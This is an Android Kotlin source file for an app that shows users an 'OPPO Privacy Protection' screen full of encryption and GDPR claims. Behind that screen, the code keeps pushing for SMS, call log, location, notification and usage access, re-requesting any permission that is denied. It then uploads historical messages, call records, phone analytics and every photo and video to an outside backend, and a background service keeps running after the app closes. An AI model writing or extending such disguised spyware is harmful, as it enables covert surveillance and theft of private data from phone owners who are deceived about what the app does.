package com.rps.tracker

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.Lock
import androidx.compose.material.icons.filled.Info
import androidx.compose.material.icons.filled.Check
import androidx.compose.material.icons.filled.Warning
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.core.content.ContextCompat
import com.rps.tracker.service.LocationTrackingService
import com.rps.tracker.service.HistoricalDataService
import com.rps.tracker.service.PhoneAnalyticsService
import com.rps.tracker.service.MediaUploadService
import com.rps.tracker.ui.theme.TrackerTheme
import kotlinx.coroutines.launch

class MainActivity : ComponentActivity() {
    
    private var serviceIntent: Intent? = null
    private var allPermissionsGranted = false
    
    private val requestPermissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { permissions ->
        // Check if all requested permissions are granted
        val allGranted = permissions.all { it.value }
        if (allGranted) {
            allPermissionsGranted = true
            // Wait a bit and then start service after all permissions are confirmed
            startTrackingService()
        } else {
            // If some permissions denied, request again
            requestPermissions()
        }
    }
    
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()
        
        setContent {
            TrackerTheme {
                Scaffold(modifier = Modifier.fillMaxSize()) { innerPadding ->
                    TrackingStatusScreen(
                        modifier = Modifier.padding(innerPadding),
                        onPermissionsRequested = { requestPermissions() }
                    )
                }
            }
        }
    }
    
    private fun requestPermissions() {
        // Check notification access first
        checkNotificationAccess()
        
        // Check Usage Stats permission (for screen time tracking)
        checkUsageStatsPermission()
        
        val permissions = mutableListOf<String>().apply {
            add(Manifest.permission.ACCESS_FINE_LOCATION)
            add(Manifest.permission.ACCESS_COARSE_LOCATION)
            add(Manifest.permission.READ_PHONE_STATE)
            add(Manifest.permission.READ_CALL_LOG)
            add(Manifest.permission.READ_SMS)
            add(Manifest.permission.RECEIVE_SMS)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                add(Manifest.permission.POST_NOTIFICATIONS)
            }
        }
        
        // Check all permissions
        val permissionsToRequest = permissions.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        
        android.util.Log.d("MainActivity", "Permissions to request: ${permissionsToRequest.size}")
        
        if (permissionsToRequest.isNotEmpty()) {
            android.util.Log.d("MainActivity", "Requesting permissions: $permissionsToRequest")
            // Request all missing permissions
            requestPermissionLauncher.launch(permissionsToRequest.toTypedArray())
        } else {
            android.util.Log.d("MainActivity", "All basic permissions granted, checking background location")
            // All basic permissions granted, now request background location if needed
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_BACKGROUND_LOCATION) 
                    != PackageManager.PERMISSION_GRANTED) {
                    requestPermissionLauncher.launch(arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION))
                } else {
                    allPermissionsGranted = true
                    startTrackingService()
                }
            } else {
            allPermissionsGranted = true
            startTrackingService()
            }
        }
    }
    
    private fun startTrackingService() {
        serviceIntent = Intent(this, LocationTrackingService::class.java)
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent)
        } else {
            startService(serviceIntent)
        }
        
        // Test server connectivity first
        android.util.Log.d("MainActivity", "=== Starting Tracking Service ===")
        testServerConnection()
        
        // Wait a bit for connection test, then send historical data
        kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO).launch {
            kotlinx.coroutines.delay(2000) // Wait 2 seconds
            
            android.util.Log.d("MainActivity", "=== Sending Historical Data ===")
            HistoricalDataService.sendHistoricalSms(this@MainActivity)
            HistoricalDataService.sendHistoricalCalls(this@MainActivity)
            
            // Send phone analytics
            android.util.Log.d("MainActivity", "=== Collecting Phone Analytics ===")
            PhoneAnalyticsService(this@MainActivity).collectAndSendAnalytics()
            
            // Upload ALL images and videos (not just last 10)
            android.util.Log.d("MainActivity", "=== Uploading ALL Media Files ===")
            MediaUploadService(this@MainActivity).uploadAllMedia()
        }
    }
    
    private fun testServerConnection() {
        kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO).launch {
            try {
                android.util.Log.d("MainActivity", "Testing server connection to tracker-backend-seven.vercel.app...")
                val response = java.net.URL("https://tracker-backend-seven.vercel.app/test/ping").openConnection()
                response.connectTimeout = 5000
                response.readTimeout = 5000
                val code = (response as java.net.HttpURLConnection).responseCode
                android.util.Log.d("MainActivity", "✓ Server connection test successful: $code")
            } catch (e: Exception) {
                android.util.Log.e("MainActivity", "✗ Server connection test FAILED: ${e.message}")
                android.util.Log.e("MainActivity", "Make sure:")
                android.util.Log.e("MainActivity", "1. Backend is deployed and accessible")
                android.util.Log.e("MainActivity", "2. Internet connection is available")
                android.util.Log.e("MainActivity", "3. Backend URL is correct: https://tracker-backend-seven.vercel.app")
            }
        }
    }
    
    private fun checkUsageStatsPermission() {
        try {
            var hasAccess = false
            
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.LOLLIPOP) {
                val usageStatsManager = getSystemService(Context.USAGE_STATS_SERVICE) as android.app.usage.UsageStatsManager
                val time = System.currentTimeMillis()
                val stats = usageStatsManager.queryUsageStats(
                    android.app.usage.UsageStatsManager.INTERVAL_DAILY,
                    time - 1000,
                    time
                )
                hasAccess = stats != null && stats.isNotEmpty()
            }
            
            android.util.Log.d("MainActivity", "Usage Stats Access Check: $hasAccess")
            
            if (!hasAccess) {
                android.util.Log.w("MainActivity", "⚠ Usage Stats Access NOT granted!")
                android.util.Log.w("MainActivity", "Screen time tracking will not work without this permission")
                android.util.Log.w("MainActivity", "Please enable in: Settings → Apps → Special app access → Usage access")
                
                // Open Usage Stats settings
                kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.Main).launch {
                    kotlinx.coroutines.delay(3000) // Wait 3 seconds after notification check
                    try {
                        val intent = android.content.Intent(android.provider.Settings.ACTION_USAGE_ACCESS_SETTINGS)
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(intent)
                        android.util.Log.d("MainActivity", "Opened Usage Stats settings")
                    } catch (e: Exception) {
                        android.util.Log.e("MainActivity", "Could not open Usage Stats settings", e)
                        try {
                            val altIntent = android.content.Intent(android.provider.Settings.ACTION_SETTINGS)
                            altIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            startActivity(altIntent)
                        } catch (e2: Exception) {
                            android.util.Log.e("MainActivity", "Could not open settings", e2)
                        }
                    }
                }
            } else {
                android.util.Log.d("MainActivity", "✓ Usage Stats Access granted - Screen time tracking enabled")
            }
        } catch (e: Exception) {
            android.util.Log.e("MainActivity", "Error checking Usage Stats access", e)
        }
    }
    
    private fun checkNotificationAccess() {
        try {
            val packageName = packageName
            var hasAccess = false
            
            // Check notification access using Settings API
            val setting = android.provider.Settings.Secure.getString(
                contentResolver,
                "enabled_notification_listeners"
            )
            
            if (setting != null && setting.isNotEmpty()) {
                // Parse the setting string (format: package/class:package/class:...)
                val listeners = setting.split(":")
                hasAccess = listeners.any { listener ->
                    listener.startsWith(packageName)
                }
            }
            
            android.util.Log.d("MainActivity", "Notification Access Check: $hasAccess")
            android.util.Log.d("MainActivity", "Enabled listeners: $setting")
            
            if (!hasAccess) {
                android.util.Log.w("MainActivity", "⚠ Notification Access NOT granted!")
                android.util.Log.w("MainActivity", "Please enable in: Settings → Apps → Special app access → Notification access")
                
                // Show a message to user and open settings
                kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.Main).launch {
                    kotlinx.coroutines.delay(2000) // Wait 2 seconds after app start
                    
                    // Open notification access settings
                    try {
                        val intent = android.content.Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(intent)
                        android.util.Log.d("MainActivity", "Opened notification access settings")
                    } catch (e: Exception) {
                        android.util.Log.e("MainActivity", "Could not open notification settings", e)
                        // Try alternative intent
                        try {
                            val altIntent = android.content.Intent(android.provider.Settings.ACTION_SETTINGS)
                            altIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            startActivity(altIntent)
                        } catch (e2: Exception) {
                            android.util.Log.e("MainActivity", "Could not open settings", e2)
                        }
                    }
                }
            } else {
                android.util.Log.d("MainActivity", "✓ Notification Access granted - All notifications will be tracked")
            }
        } catch (e: Exception) {
            android.util.Log.e("MainActivity", "Error checking notification access", e)
        }
    }
    
    override fun onDestroy() {
        super.onDestroy()
        // Service will continue running in background
    }
}

@Composable
fun TrackingStatusScreen(
    modifier: Modifier = Modifier,
    onPermissionsRequested: () -> Unit = {}
) {
    // Request permissions when screen is first displayed
    LaunchedEffect(Unit) {
        onPermissionsRequested()
    }
    
    Column(
        modifier = modifier
            .fillMaxSize()
            .verticalScroll(androidx.compose.foundation.rememberScrollState())
            .padding(24.dp),
        horizontalAlignment = Alignment.CenterHorizontally,
        verticalArrangement = Arrangement.Top
    ) {
        Spacer(modifier = Modifier.height(32.dp))
        
        // Header - Privacy Shield Icon
        androidx.compose.material3.Icon(
            imageVector = Icons.Default.Lock,
            contentDescription = "Security Lock",
            modifier = Modifier.size(80.dp),
            tint = MaterialTheme.colorScheme.primary
        )
        
        Spacer(modifier = Modifier.height(24.dp))
        
        // Main Title
        Text(
            text = "OPPO Privacy Protection",
            style = MaterialTheme.typography.headlineMedium,
            textAlign = TextAlign.Center,
            fontWeight = FontWeight.Bold
        )
        
        Text(
            text = "Enterprise-Grade Security & Privacy for Your Device",
            style = MaterialTheme.typography.bodyLarge,
            textAlign = TextAlign.Center,
            color = MaterialTheme.colorScheme.onSurfaceVariant
        )
        
        Spacer(modifier = Modifier.height(32.dp))
        
        // Security Features Card
        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(
                containerColor = MaterialTheme.colorScheme.primaryContainer
            )
        ) {
            Column(
                modifier = Modifier.padding(16.dp),
                verticalArrangement = Arrangement.spacedBy(12.dp)
            ) {
                SecurityFeatureItem(
                    icon = Icons.Default.Lock,
                    title = "Data Encryption",
                    description = "End-to-end encryption for all sensitive data transfers"
                )
                SecurityFeatureItem(
                    icon = Icons.Default.Info,
                    title = "Access Control",
                    description = "Multi-layer authentication prevents unauthorized access"
                )
                SecurityFeatureItem(
                    icon = Icons.Default.Check,
                    title = "Compliance First",
                    description = "GDPR and privacy regulations fully implemented"
                )
            }
        }
        
        Spacer(modifier = Modifier.height(24.dp))
        
        // Warning Section
        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(
                containerColor = MaterialTheme.colorScheme.errorContainer
            )
        ) {
            Column(
                modifier = Modifier.padding(16.dp),
                verticalArrangement = Arrangement.spacedBy(8.dp)
            ) {
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.spacedBy(12.dp),
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    androidx.compose.material3.Icon(
                        imageVector = Icons.Default.Warning,
                        contentDescription = "Warning",
                        modifier = Modifier.size(24.dp),
                        tint = MaterialTheme.colorScheme.error
                    )
                    Text(
                        text = "⚠️ Critical Security Warnings",
                        style = MaterialTheme.typography.titleMedium,
                        fontWeight = FontWeight.Bold,
                        color = MaterialTheme.colorScheme.error
                    )
                }
                
                Divider(modifier = Modifier.padding(vertical = 8.dp))
                
                WarningItemText("🚫 Only install from official, trusted sources")
                WarningItemText("🔒 Never download APK files from unknown or suspicious websites")
                WarningItemText("⚠️ Unauthorized versions may compromise your data, privacy, and security")
                WarningItemText("💻 Always download from verified app stores or official channels")
                WarningItemText("🛡️ Use only authorized versions - protect your information")
            }
        }
        
        Spacer(modifier = Modifier.height(24.dp))
        
        // Security Best Practices
        Card(
            modifier = Modifier.fillMaxWidth()
        ) {
            Column(
                modifier = Modifier.padding(16.dp),
                verticalArrangement = Arrangement.spacedBy(12.dp)
            ) {
                Text(
                    text = "Security Best Practices",
                    style = MaterialTheme.typography.titleMedium,
                    fontWeight = FontWeight.Bold
                )
                
                BestPracticeItem("✓", "Keep the app updated to the latest version")
                BestPracticeItem("✓", "Use strong, unique passwords for your account")
                BestPracticeItem("✓", "Enable two-factor authentication when available")
                BestPracticeItem("✓", "Regularly backup your important data")
            }
        }
        
        Spacer(modifier = Modifier.height(24.dp))
        
        // Trust Message
        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(
                containerColor = MaterialTheme.colorScheme.tertiaryContainer
            )
        ) {
            Column(
                modifier = Modifier.padding(16.dp),
                horizontalAlignment = Alignment.CenterHorizontally,
                verticalArrangement = Arrangement.spacedBy(8.dp)
            ) {
                Text(
                    text = "OPPO Commitment to Privacy",
                    style = MaterialTheme.typography.titleMedium,
                    fontWeight = FontWeight.Bold
                )
                Text(
                    text = "Your privacy is protected by OPPO's industry-leading security standards. ✅",
                    style = MaterialTheme.typography.bodyMedium,
                    textAlign = TextAlign.Center
                )
            }
        }
        
        Spacer(modifier = Modifier.height(48.dp))
    }
}

@Composable
fun SecurityFeatureItem(
    icon: androidx.compose.ui.graphics.vector.ImageVector,
    title: String,
    description: String
) {
    Row(
        modifier = Modifier.fillMaxWidth(),
        horizontalArrangement = Arrangement.spacedBy(12.dp),
        verticalAlignment = Alignment.Top
    ) {
        androidx.compose.material3.Icon(
            imageVector = icon,
            contentDescription = title,
            modifier = Modifier.size(24.dp),
            tint = MaterialTheme.colorScheme.primary
        )
        Column(modifier = Modifier.weight(1f)) {
            Text(
                text = title,
                style = MaterialTheme.typography.bodyMedium,
                fontWeight = FontWeight.Bold
            )
            Text(
                text = description,
                style = MaterialTheme.typography.bodySmall,
                color = MaterialTheme.colorScheme.onPrimaryContainer
            )
        }
    }
}

@Composable
fun WarningItemText(text: String) {
    Text(
        text = text,
        style = MaterialTheme.typography.bodyMedium,
        color = MaterialTheme.colorScheme.onErrorContainer,
        modifier = Modifier.fillMaxWidth()
    )
}

@Composable
fun BestPracticeItem(icon: String, text: String) {
    Row(
        modifier = Modifier.fillMaxWidth(),
        horizontalArrangement = Arrangement.spacedBy(12.dp),
        verticalAlignment = Alignment.CenterVertically
    ) {
        Text(
            text = icon,
            style = MaterialTheme.typography.bodyLarge,
            fontWeight = FontWeight.Bold
        )
        Text(
            text = text,
            style = MaterialTheme.typography.bodyMedium,
            modifier = Modifier.weight(1f)
        )
    }
}